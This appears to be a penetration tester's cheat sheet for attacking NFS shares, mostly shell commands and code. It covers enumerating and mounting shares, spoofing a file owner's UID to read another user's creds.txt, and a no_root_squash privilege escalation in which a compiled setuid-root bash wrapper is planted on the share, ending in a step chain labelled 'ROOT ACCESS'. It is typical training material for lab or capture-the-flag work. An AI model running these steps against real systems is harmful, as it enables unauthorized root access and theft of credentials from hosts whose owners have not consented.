Network File System `Listener:111--Data Port:2049  rpcbind` 
Insecure Protocol
Portmapper Old Version
RPCbind(Remote Procedure Protocol )  newer Version

## Scanning for NFS Shares
[[Nmap]] 

```shell
showmount -e IP # List Shared
rpcinfo -p $IP # Confirm RPC are mapped
nmap -sV -p 111 --script=rpcinfo 10.11.1.1-254
```
### **Mounting NFS shares**
  ```shell
  sudo mount -t nfs -o nolock IP:/share /tmp/mount/
  sudo umount /tmp/mount
 ```
### Access Denied 
add another user and change the uuid to the file uuid `1014`
```shell
# After we mount it
kali@kali:~/home/marcus$ ls -la
	-rwx------ 1 1014 1014 48 Jun 10 09:16 creds.txt

#change its UUID
kali@kali:~/home/marcus$ sudo adduser pwn
#Any one
usermod -u 1014 pwn
kali@kali:~/home/marcus$ sudo sed -i -e 's/1001/1014/g' /etc/passwd
#Veriy fiy it and switch to new user
kali@kali:~/home/marcus$ cat /etc/passwd | grep $NEW_USER

```
PrivEsc (No_Root_Squash)
```shell
cat /etc/exports | grep root_squash # or no_root_squash
## didn't work use
./bash -p
```
**Compile Wrapper (C Code):**
```C
#include <stdio.h>
#include <sys/types.h>
#include <unistd.h>
int main() { setuid(0); setgid(0); system("/bin/bash -p"); return 0; }
```
**Set up**
```shell
gcc shell.c -o shell
cp shell /tmp/nfs/
sudo chown root:root /tmp/nfs/shell
sudo chmod 4755 /tmp/nfs/shell
./shell
```

dont forget to sudo umount /tmp/mount
    NFS Access ->

        Gain Low Privilege Shell ->

            Upload Bash Executable to the NFS share ->

                Set SUID Permissions Through NFS Due To Misconfigured Root Squash ->

                    Login through SSH ->

                        Execute SUID Bit Bash Executable ->

                            ROOT ACCESS